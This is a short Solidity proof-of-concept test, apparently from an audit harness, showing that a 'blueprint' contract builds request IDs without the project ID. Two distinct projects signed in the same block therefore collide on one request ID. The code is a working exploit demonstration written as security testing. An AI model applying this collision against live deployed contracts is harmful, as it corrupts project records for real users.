// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L09_r2 is ExhibitHarness {
    uint256 internal constant PK = 0xA11CE;

    function _sig(bytes32 projectId, string memory rec, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address signer = vm.addr(PK);
        _victim(signer);
        _attacker(address(this));
        _protocol(address(blueprint));

        bytes32 p1 = bytes32(uint256(0x1111));
        bytes32 p2 = bytes32(uint256(0x2222));
        string memory rec = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://app.crestal.network";

        // Two distinct projects, same signer, same recParam/serverURL, same block.
        // requestID = keccak(timestamp, userAddress, base64RecParam, chainid) omits projectId.
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(p1, rec, url, _sig(p1, rec, url));
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(p2, rec, url, _sig(p2, rec, url));

        assertEq(req1, req2, "requestID collision across distinct projects");
        assertEq(blueprint.totalProposalRequest(), 2, "two requests counted");

        (, bytes32 stored1,) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(p2);
        assertEq(stored1, stored2, "both projects share one requestID");
    }
}
